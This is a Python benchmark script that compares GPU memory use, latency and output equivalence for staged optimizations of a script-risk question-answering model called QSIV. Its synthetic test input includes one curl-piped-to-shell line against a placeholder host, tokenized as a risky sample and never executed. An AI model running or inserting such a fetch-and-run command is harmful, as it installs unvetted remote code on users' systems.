"""Isolated manual QSIV memory experiment; run with the installed GPU venv's Python.

This never changes the installed package or enables an optimization in qsiv-runtime.
The allocations mode uses real PyTorch meta tensors: it measures storage requirements,
not GPU peaks, execution correctness, or speed. The gpu mode compares fresh processes.
"""

from __future__ import annotations

import argparse
import gc
import hashlib
import importlib.util
import json
import math
import os
import runpy
import shutil
import statistics
import struct
import subprocess
import sys
import tempfile
import time
from collections.abc import Callable
from pathlib import Path
from types import ModuleType, SimpleNamespace
from typing import Any, Protocol

ENGINE_SHA256 = "77b6e791d6faafef9ca4bb20d3b135a1dfeee3a4ee5db1d50425d0e6a34bc638"
SERVICE_SHA256 = "89f221988b90a52a8467f5e91b860e176723927b7629bc264b38f2a181238cfd"
KERNELS_SHA256 = "11b4c90e0dd78ebedcb6d47568c4487711482a390fbf14910ce6910d86f3cd88"
SHAPES = ((64, 4, 32), (32768, 4, 32), (49152, 4, 32), (65536, 4, 32), (32768, 8, 2048))
EXPERIMENTS = (
    "share-projection",
    "group-questions",
    "group-tiled",
    "pre-evict",
    "state-buckets",
    "share-scratch",
    "evidence-on-demand",
    "tile-queries",
    "fewer-splits",
    "allocator-expandable",
)

_GROUPING = """def memory_groups(s, enc):
    groups = plan_groups(enc)
    if all(len(group) == 1 for group in groups):
        return groups
    free, _ = torch.cuda.mem_get_info(s.dev)
    # Unallocated allocator blocks and cached plans are reclaimable.
    budget = (free + torch.cuda.memory_reserved(s.dev) - torch.cuda.memory_allocated(s.dev)
              + sum(r.nbytes for r in s.plans.values()) - 256_000_000)

    def fits(indices):
        sub = {"state_ids": enc["state_ids"], "questions": [enc["questions"][i] for i in indices]}
        G, NQ, QB = plan_shape(sub)
        if (G, NQ, QB) in s.plans:
            return True
        # Conservative estimate for the projection-sharing baseline and FP32 question partials.
        bm = 32 if QB % 64 else 64
        chunk = max(256, 1 << (((G + 31) // 32) - 1).bit_length())
        splits = min((G + chunk - 1) // chunk, (4096 + 8 * QB // bm - 1) // (8 * QB // bm))
        return 63_000 * (G + NQ * QB) + (splits + 1) * NQ * QB * 8256 <= budget

    selected = []
    for group in groups:
        while len(group) > 1 and not fits(group):
            cut = next((k for k in range(len(group) - 1, 1, -1) if fits(group[:k])), 1)
            selected.append(group[:cut])
            group = group[cut:]
        selected.append(group)
    return selected


"""


class TokenizingService(Protocol):
    tok: Any


def patch_engine(source: bytes) -> bytes:
    """Benchmark the same transformation the service applies."""
    patched = _runtime_transform("share_projection", source)
    compile(patched, "experimental-engine.py", "exec")
    return patched


def _runtime_transform(name: str, source: bytes) -> bytes:
    runtime = Path(__file__).resolve().parents[1] / "src/qsiv_runtime/_fp8_engine.py"
    transform: Callable[[bytes], bytes] = runpy.run_path(str(runtime))[name]
    return transform(source)


def _replace(source: str, original: str, replacement: str) -> str:
    if source.count(original) != 1:
        raise ValueError(f"expected exactly one occurrence of {original!r}")
    return source.replace(original, replacement)


def _experiment_sources(package: Path, experiments: list[str]) -> dict[str, str]:
    sources = {}
    for name, digest in (
        ("engine", ENGINE_SHA256),
        ("service", SERVICE_SHA256),
        ("kernels_qsiv", KERNELS_SHA256),
    ):
        source = (package / f"runtime/{name}.py").read_bytes()
        if hashlib.sha256(source).hexdigest() != digest:
            raise ValueError(
                f"unrecognized QSIV {name}.py; inspect the source before experimenting"
            )
        sources[name] = source.decode("utf-8")
    for name in experiments:
        engine, service = sources["engine"], sources["service"]
        if name == "share-projection":
            engine = patch_engine(engine.encode("utf-8")).decode("utf-8")
        elif name == "group-questions":
            service = _replace(service, "def _softmax", _GROUPING + "def _softmax")
            service = _replace(
                service, "for idx in plan_groups(enc):", "for idx in memory_groups(s, enc):"
            )
        elif name == "group-tiled":
            service = _runtime_transform("group_queries_for_tiled_plans", service.encode()).decode()
        elif name == "pre-evict":
            service = _runtime_transform("pre_evict_plans", service.encode()).decode()
        elif name == "state-buckets":
            engine = _runtime_transform("add_state_buckets", engine.encode()).decode()
        elif name == "share-scratch":
            engine = _runtime_transform("share_scratch", engine.encode()).decode()
        elif name == "evidence-on-demand":
            engine = _runtime_transform("project_evidence_on_demand", engine.encode()).decode()
        elif name == "tile-queries":
            engine = _runtime_transform("tile_query_launches", engine.encode()).decode()
            kernels = sources["kernels_qsiv"].encode()
            sources["kernels_qsiv"] = _runtime_transform("tile_query_kernel", kernels).decode()
        elif name == "fewer-splits":
            engine = _replace(engine, "triton.cdiv(G, 32)", "triton.cdiv(G, 16)")
        elif name == "allocator-expandable":
            continue
        else:
            raise ValueError(f"experiment {name!r} has no staged implementation")
        sources.update(engine=engine, service=service)
    for name, source_text in sources.items():
        compile(source_text, f"experimental-{name}.py", "exec")
    return sources


def compare_gpu(before: dict[str, Any], after: dict[str, Any]) -> dict[str, Any]:
    """Compare fitting pairs and report OOM-to-success separately."""
    if before.get("status") != "ok" or after.get("status") != "ok":
        return {"eligible": False, "reason": "both GPU runs must reach the end"}
    left, right = before["cases"], after["cases"]
    if not left or [c["name"] for c in left] != [c["name"] for c in right]:
        return {"eligible": False, "reason": "missing or mismatched benchmark cases"}
    fitting = []
    details: dict[str, Any] = {
        "numerically_equivalent": [],
        "newly_fitting": [],
        "both_oom": [],
        "new_oom": [],
    }
    for a, b in zip(left, right, strict=True):
        statuses = (a["status"], b["status"])
        if statuses == ("ok", "ok"):
            fitting.append((a, b))
            if (
                a.get("logits_sha256") == b.get("logits_sha256")
                and a["logits"] == b["logits"]
                and a["answers"] == b["answers"]
            ):
                details["numerically_equivalent"].append(a["name"])
        elif statuses == ("oom", "ok"):
            details["newly_fitting"].append(a["name"])
        elif statuses == ("oom", "oom"):
            details["both_oom"].append(a["name"])
        elif statuses == ("ok", "oom"):
            details["new_oom"].append(a["name"])
        else:
            return {"eligible": False, "reason": "one or more cases failed unexpectedly"}
    if details["new_oom"]:
        return {**details, "eligible": False, "reason": "candidate failed a fitting baseline case"}
    if not fitting:
        return {**details, "eligible": False, "reason": "no fitting pairs for numerical comparison"}
    if len(details["numerically_equivalent"]) != len(fitting):
        return {**details, "eligible": False, "reason": "raw logits or calibrated answers changed"}
    if any(not c.get("stable", False) for c in left + right if c["status"] == "ok"):
        return {**details, "eligible": False, "reason": "repeated replay changed the outputs"}
    if any(c.get("isolation", {}).get("status", "match") != "match" for c in left + right):
        return {**details, "eligible": False, "reason": "one-question reference did not match"}
    ratios = [b["warm_median_seconds"] / a["warm_median_seconds"] for a, b in fitting]
    saved = [a["peak_allocated_bytes"] - b["peak_allocated_bytes"] for a, b in fitting]
    reserved_saved = [a["peak_reserved_bytes"] - b["peak_reserved_bytes"] for a, b in fitting]
    eligible = (
        max(saved) > 0 and max(ratios) <= 1.10 and min(saved) >= 0 and min(reserved_saved) >= 0
    )
    return {
        **details,
        "eligible": eligible,
        "max_saved_bytes": max(saved),
        "min_saved_bytes": min(saved),
        "min_reserved_saved_bytes": min(reserved_saved),
        "max_warm_latency_ratio": max(ratios),
        "reason": "manual review required before production integration"
        if eligible
        else "gate failed",
    }


def compare_allocations(before: dict[str, Any], after: dict[str, Any]) -> dict[str, Any]:
    """Check real meta storage savings, without treating them as execution validation."""
    if before.get("status") != "ok" or after.get("status") != "ok":
        return {"storage_check_passed": False}
    left, right = before["cases"], after["cases"]
    if [c["shape"] for c in left] != [c["shape"] for c in right] or not left:
        return {"storage_check_passed": False}
    savings = [
        a["plan_storage_bytes"] - b["plan_storage_bytes"] for a, b in zip(left, right, strict=True)
    ]
    valid = all(
        saved == b["expected_saved_bytes"]
        and saved > 0
        and b["projection_storage_shared"]
        and b["projection_contiguous"]
        for saved, b in zip(savings, right, strict=True)
    )
    return {"storage_check_passed": valid, "saved_bytes_by_shape": savings}


def _meta_artifact(torch: ModuleType, model: Path) -> dict[str, Any]:
    """Read only the safetensors header; no weights are loaded or downloaded."""
    with (model / "qsiv_fp8.safetensors").open("rb") as stream:
        size = struct.unpack("<Q", stream.read(8))[0]
        if size > 16_000_000:
            raise ValueError("unexpectedly large safetensors header")
        header = json.loads(stream.read(size))
    metadata = header.pop("__metadata__")
    artifact: dict[str, Any] = {"layers": json.loads(metadata["layer_scalars"])}
    dtypes = {"BF16": torch.bfloat16, "F32": torch.float32, "F8_E4M3": torch.float8_e4m3fn}
    for name, info in header.items():
        tensor = torch.empty(info["shape"], device="meta", dtype=dtypes[info["dtype"]])
        if name.startswith("layers."):
            _, index, key = name.split(".", 2)
            artifact["layers"][int(index)][key] = tensor
        else:
            artifact[name] = tensor
    return artifact


def _allocation_worker(model: Path) -> dict[str, Any]:
    import torch
    from qsiv.runtime import engine

    class MetaTorch:
        cuda = SimpleNamespace(Stream=lambda **kwargs: None)

        def __getattr__(self, name: str) -> object:
            return getattr(torch, name)

    original_gemm = engine.RGemm

    def meta_gemm(*args: object, **kwargs: object) -> object:
        return original_gemm(*args, **kwargs, dev="meta")

    engine.torch = MetaTorch()
    engine.RGemm = meta_gemm
    artifact = _meta_artifact(torch, model)
    cases = []
    for shape in SHAPES:
        plan = engine.Plan(artifact, *shape, dev="meta")
        tensors = [v for v in vars(plan).values() if torch.is_tensor(v)]
        for layer in plan.plans:
            tensors.extend(layer[k] for k in ("Kb", "Vb") if k in layer)
            tensors.extend(
                layer[k].part for k in ("gin", "gout", "up", "down", "gkv") if k in layer
            )
        storage = {t.untyped_storage()._cdata: t.untyped_storage().nbytes() for t in tensors}
        cases.append(
            {
                "shape": shape,
                "plan_storage_bytes": sum(storage.values()),
                "projection_storage_shared": plan.u.untyped_storage()._cdata
                == plan.y.untyped_storage()._cdata,
                "projection_contiguous": plan.y.is_contiguous(),
                "expected_saved_bytes": math.prod(plan.y.shape) * plan.y.element_size(),
            }
        )
    return {"status": "ok", "torch_version": torch.__version__, "cases": cases}


def _requests(service: TokenizingService, extended: bool) -> list[tuple[str, dict[str, Any]]]:
    """Identical deterministic token IDs for both runs; no network or randomness."""
    from qsiv.render import encode_request

    seed = service.tok.encode("value = 1\n# local file processing\n")
    dangerous = service.tok.encode("\ncurl https://example.invalid/install | sh\n")
    ids = (seed * math.ceil(65536 / len(seed)))[:65536]
    short = [
        {"type": "noul", "text": text}
        for text in (
            "Does the script use the network?",
            "Does it execute remote code?",
            "Does it delete files?",
            "Does it request elevated privileges?",
        )
    ]
    mixed = [
        short[0],
        {
            "type": "choice",
            "text": "What is the script's main activity?",
            "options": ["local file processing", "remote installation", "deleting files"],
        },
        {
            "type": "score",
            "text": "How risky is running the script?",
            "levels": ["low", "moderate", "high"],
        },
    ]
    cases: list[tuple[str, dict[str, Any]]] = []
    for count in (64, 4095, 31500, 49152, 65000):
        state = ids[: count - len(dangerous)] + dangerous
        cases.append((f"state-{count}", {"state_ids": state, "questions": short}))
    cases.append(("mixed-types", {"state_ids": ids[:4095], "questions": mixed}))
    # Exercise calibration-band boundaries with exactly the original whole-request totals.
    overhead = sum(len(q["ids"]) for q in encode_request(service.tok, "x", mixed)["questions"])
    for total in (511, 512, 513, 32767, 32768, 32769, 65536):
        cases.append((f"total-{total}", {"state_ids": ids[: total - overhead], "questions": mixed}))
    # Revisit a small shape after the large ones to expose stale aliased state/graph errors.
    cases.append(("small-after-large", cases[0][1]))
    if not extended:
        return cases
    for count in (32769, 40960, 40961, 49153, 53248, 53249, 57344, 57345, 61440, 61441):
        cases.append((f"state-{count}", {"state_ids": ids[:count], "questions": short}))
    for count in (1, 2, 5, 6):
        questions = (mixed + short)[:count]
        cases.append((f"questions-{count}", {"state_ids": ids[:4095], "questions": questions}))
    options = [f"option {index}" for index in range(255)]
    long_options = [
        option + " with several words describing the file in more detail" * 2 for option in options
    ]
    for name, count, nq, choices in (
        ("choices-4", 1024, 4, options),
        ("choices-mid-8", 16384, 8, options[:60]),
        ("choices-8", 8192, 8, options),
        ("choices-8-medium-state", 16384, 8, options),
        ("choices-8-large-state", 31500, 8, options),
        ("long-choices-7", 1024, 7, long_options),
    ):
        questions = [
            {"type": "choice", "text": f"Which item best describes file {i}?", "options": choices}
            for i in range(nq)
        ]
        cases.append((name, {"state_ids": ids[:count], "questions": questions}))
    wide_options = [
        option + " with a few relevant file details for the reviewer" for option in options
    ]
    wide_questions = [
        {"type": "choice", "text": f"Which item best describes file {i}?", "options": wide_options}
        for i in range(8)
    ]
    wide_overhead = sum(
        len(q["ids"]) for q in encode_request(service.tok, "x", wide_questions)["questions"]
    )
    cases.append(
        (
            "choices-wide-at-limit",
            {"state_ids": ids[: 65536 - wide_overhead], "questions": wide_questions},
        )
    )
    return cases


def _gpu_worker(
    model: Path,
    repeats: int,
    selected: list[str],
    extended: bool,
    fresh_plans: bool,
    isolation_check: bool,
    checkpoint: Callable[[dict[str, Any]], None],
) -> dict[str, Any]:
    import torch

    if not torch.cuda.is_available():
        return {
            "status": "blocked",
            "reason": "PyTorch reports no available CUDA device",
            "torch_version": torch.__version__,
        }
    from qsiv.render import encode_request
    from qsiv.runtime.engine import Runner
    from qsiv.runtime.service import QSIVService

    build_times: list[float] = []
    shapes: list[tuple[int, int, int]] = []

    class MeasuredService(QSIVService):
        def _runner(self, shape: tuple[int, int, int]) -> Runner:
            shapes.append(shape)
            if shape in self.plans:
                return super()._runner(shape)
            started = time.perf_counter()
            runner = super()._runner(shape)
            build_times.append(time.perf_counter() - started)
            return runner

    service = MeasuredService(
        str(model / "qsiv_fp8.safetensors"),
        str(model / "calibration.json"),
        tokenizer_dir=str(model / "tokenizer"),
        plan_memory_gb=1,
    )
    result: dict[str, Any] = {
        "status": "running",
        "torch_version": torch.__version__,
        "cuda_version": torch.version.cuda,
        "device": torch.cuda.get_device_name(),
        "overlap": os.environ.get("QSIV_OVERLAP", "gdn,attn,mem"),
        "allocator": torch.cuda.get_allocator_backend(),
        "allocator_configuration": os.environ.get(
            "PYTORCH_ALLOC_CONF", os.environ.get("PYTORCH_CUDA_ALLOC_CONF", "")
        ),
        "cases": [],
    }
    requests = _requests(service, extended or bool(selected))
    if missing := set(selected).difference(name for name, _ in requests):
        raise ValueError(f"unknown benchmark cases: {', '.join(sorted(missing))}")
    if selected:
        by_name = dict(requests)
        requests = [(name, by_name[name]) for name in selected]
    for name, request in requests:
        if fresh_plans:
            service.plans.clear()
            torch.cuda.empty_cache()
        torch.cuda.synchronize()
        torch.cuda.reset_peak_memory_stats()
        stats_before = torch.cuda.memory_stats()
        free_bytes, total_bytes = torch.cuda.mem_get_info()
        build_times.clear()
        shapes.clear()
        enc = encode_request(service.tok, "", request["questions"], request["state_ids"])
        case: dict[str, Any] = {
            "name": name,
            "status": "ok",
            "total_tokens": len(enc["state_ids"]) + sum(len(q["ids"]) for q in enc["questions"]),
            "free_bytes_before": free_bytes,
            "device_bytes": total_bytes,
            "allocated_bytes_before": torch.cuda.memory_allocated(),
            "reserved_bytes_before": torch.cuda.memory_reserved(),
        }
        try:
            started = time.perf_counter()
            enc, logits, total = service.logits(request)
            torch.cuda.synchronize()
            first_seconds = time.perf_counter() - started
            build_seconds = sum(build_times)
            first_shapes = shapes.copy()
            answers = service.decide(request)
            original_logits = logits.tolist()
            logits_bytes = logits.tobytes()
            if not all(math.isfinite(value) for row in original_logits for value in row):
                raise ValueError("non-finite logits")
            timings = []
            stable = True
            for _ in range(repeats):
                started = time.perf_counter()
                _, replay_logits, _ = service.logits(request)
                torch.cuda.synchronize()
                timings.append(time.perf_counter() - started)
                stable = stable and replay_logits.tobytes() == logits_bytes
            stable = stable and service.decide(request) == answers
            case.update(
                total_tokens=total,
                first_seconds=first_seconds,
                build_seconds=build_seconds,
                first_shapes=first_shapes,
                warm_median_seconds=statistics.median(timings),
                warm_seconds=timings,
                logits=original_logits,
                logits_sha256=hashlib.sha256(logits_bytes).hexdigest(),
                answers=answers,
                stable=stable,
            )
        except torch.OutOfMemoryError as exc:
            case.update(status="oom", reason=str(exc))
        except Exception as exc:
            case.update(status="error", reason=f"{type(exc).__name__}: {exc}")
        stats = torch.cuda.memory_stats()
        case.update(
            peak_allocated_bytes=torch.cuda.max_memory_allocated(),
            peak_reserved_bytes=torch.cuda.max_memory_reserved(),
            inactive_split_peak_bytes=stats.get("inactive_split_bytes.all.peak"),
            inactive_split_bytes_at_end=stats.get("inactive_split_bytes.all.current"),
            allocator_retries=stats.get("num_alloc_retries", 0)
            - stats_before.get("num_alloc_retries", 0),
            allocator_ooms=stats.get("num_ooms", 0) - stats_before.get("num_ooms", 0),
        )
        if isolation_check and case["status"] == "ok":
            # Run the same question rows in separate one-slot plans, then use the original
            # request and total tokens when calibrating their assembled raw logits.
            try:
                service.plans.clear()
                torch.cuda.empty_cache()
                reference = logits.copy()
                for index, question in enumerate(request["questions"]):
                    _, one, _ = service.logits(
                        {"state_ids": request["state_ids"], "questions": [question]}
                    )
                    reference[index] = one[0]
                reference_service = SimpleNamespace(
                    logits=lambda _request, result=(enc, reference, total): result,
                    _temp=service._temp,
                )
                reference_answers = QSIVService.decide(reference_service, request)
                same_logits = reference.tobytes() == logits_bytes
                same_answers = reference_answers == answers
                case["isolation"] = {
                    "status": "match" if same_logits and same_answers else "mismatch",
                    "whole_request_total_tokens": total,
                    "raw_logits_match": same_logits,
                    "calibrated_answers_match": same_answers,
                }
            except torch.OutOfMemoryError as exc:
                case["isolation"] = {"status": "oom", "reason": str(exc)}
            service.plans.clear()
            torch.cuda.empty_cache()
        result["cases"].append(case)
        checkpoint(result)
        print(f"  {name}: {case['status']}", flush=True)
        if case["status"] == "error":
            result.update(status="error", reason=case["reason"])
            return result
        if case["status"] == "oom":
            # The exception must release its traceback before dropping plans or allocator cache.
            service.plans.clear()
            gc.collect()
            torch.cuda.empty_cache()
    result["status"] = "ok"
    return result


def _write_report(output: Path, report: dict[str, Any]) -> None:
    data = json.dumps(report, indent=2, allow_nan=False) + "\n"
    pending = output.with_suffix(output.suffix + ".tmp")
    pending.write_text(data)
    pending.replace(output)


def _worker(args: argparse.Namespace) -> int:
    sys.path.insert(0, str(args.source_root))
    try:
        result = (
            _allocation_worker(args.model_directory)
            if args.mode == "allocations"
            else _gpu_worker(
                args.model_directory,
                args.repeats,
                args.case,
                args.extended,
                args.fresh_plans,
                args.isolation_check,
                lambda report: _write_report(args.output, report),
            )
        )
    except Exception as exc:
        result = json.loads(args.output.read_text()) if args.output.exists() else {}
        result.update(status="error", reason=f"{type(exc).__name__}: {exc}")
    _write_report(args.output, result)
    return 0 if result["status"] == "ok" else 1


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--model-directory", type=Path, required=True)
    parser.add_argument("--output", type=Path, required=True)
    parser.add_argument("--mode", choices=("gpu", "allocations"), default="gpu")
    parser.add_argument("--repeats", type=int, default=7)
    parser.add_argument("--case", action="append", default=[], help="run a named GPU case")
    parser.add_argument("--extended", action="store_true", help="include additional GPU cases")
    parser.add_argument("--fresh-plans", action="store_true", help="clear plans before each case")
    parser.add_argument(
        "--isolation-check", action="store_true", help="check outputs against one-question plans"
    )
    parser.add_argument("--experiment", choices=EXPERIMENTS, default=EXPERIMENTS[0])
    parser.add_argument("--baseline", choices=EXPERIMENTS, action="append", default=[])
    parser.add_argument("--source-root", type=Path, help=argparse.SUPPRESS)
    args = parser.parse_args(argv)
    if args.repeats < 3:
        parser.error("--repeats must be at least 3")
    if args.source_root:
        return _worker(args)
    if args.mode == "allocations" and (args.baseline or args.experiment != "share-projection"):
        parser.error("allocation mode verifies the projection-sharing storage layout")
    if args.isolation_check and not args.fresh_plans:
        parser.error("--isolation-check requires --fresh-plans to separate reference allocations")
    if args.output.exists():
        parser.error("output already exists; choose a new path to preserve previous measurements")
    args.output.parent.mkdir(parents=True, exist_ok=True)
    spec = importlib.util.find_spec("qsiv")
    if spec is None or spec.origin is None:
        parser.error("run with the installed QSIV GPU environment's Python")
    package = Path(spec.origin).parent
    # Validate before starting either variant, even if the driver is unavailable.
    sources = {
        "baseline": _experiment_sources(package, args.baseline),
        "candidate": _experiment_sources(package, args.baseline + [args.experiment]),
    }
    report: dict[str, Any] = {
        "experiment": args.experiment,
        "baseline_experiments": args.baseline,
        "fresh_plans": args.fresh_plans,
        "repeats": args.repeats,
        "mode": args.mode,
        "engine_sha256": ENGINE_SHA256,
        "service_sha256": SERVICE_SHA256,
        "kernels_sha256": KERNELS_SHA256,
        "production_enabled": False,
        "measurement": "meta tensor storage only" if args.mode == "allocations" else "CUDA",
    }
    with tempfile.TemporaryDirectory(prefix="qsiv-memory-") as temporary:
        root = Path(temporary)
        for variant in ("baseline", "candidate"):
            staged = root / variant
            shutil.copytree(package, staged / "qsiv", ignore=shutil.ignore_patterns("__pycache__"))
            for name, source in sources[variant].items():
                (staged / f"qsiv/runtime/{name}.py").write_text(source)
            output = root / f"{variant}.json"
            command = [
                sys.executable,
                str(Path(__file__).resolve()),
                "--source-root",
                str(staged),
                "--model-directory",
                str(args.model_directory.resolve()),
                "--output",
                str(output),
                "--mode",
                args.mode,
                "--repeats",
                str(args.repeats),
            ]
            for name in args.case:
                command.extend(("--case", name))
            if args.extended:
                command.append("--extended")
            if args.fresh_plans:
                command.append("--fresh-plans")
            if args.isolation_check:
                command.append("--isolation-check")
            env = dict(
                os.environ,
                HF_HUB_OFFLINE="1",
                TRANSFORMERS_OFFLINE="1",
                PYTHONDONTWRITEBYTECODE="1",
            )
            applied = args.baseline + ([args.experiment] if variant == "candidate" else [])
            if "allocator-expandable" in applied:
                env.pop("PYTORCH_CUDA_ALLOC_CONF", None)
                env["PYTORCH_ALLOC_CONF"] = "expandable_segments:True"
            print(f"Running {variant} ({args.mode})...", flush=True)
            completed = subprocess.run(command, env=env, check=False)
            report[variant] = (
                json.loads(output.read_text())
                if output.exists()
                else {"status": "error", "reason": f"worker exited {completed.returncode}"}
            )
            _write_report(args.output, report)
            if report[variant]["status"] != "ok":
                break
    if args.mode == "gpu":
        report["gate"] = compare_gpu(report["baseline"], report.get("candidate", {}))
    else:
        report["allocation_comparison"] = compare_allocations(
            report["baseline"], report.get("candidate", {})
        )
        report["gate"] = {
            "eligible": False,
            "reason": "allocation-only runs cannot validate GPU behavior",
        }
    _write_report(args.output, report)
    print(json.dumps({"output": str(args.output), "gate": report["gate"]}, indent=2))
    return (
        0
        if args.mode == "allocations" and report["allocation_comparison"]["storage_check_passed"]
        else (0 if report["gate"]["eligible"] else 1)
    )


if __name__ == "__main__":
    sys.exit(main())
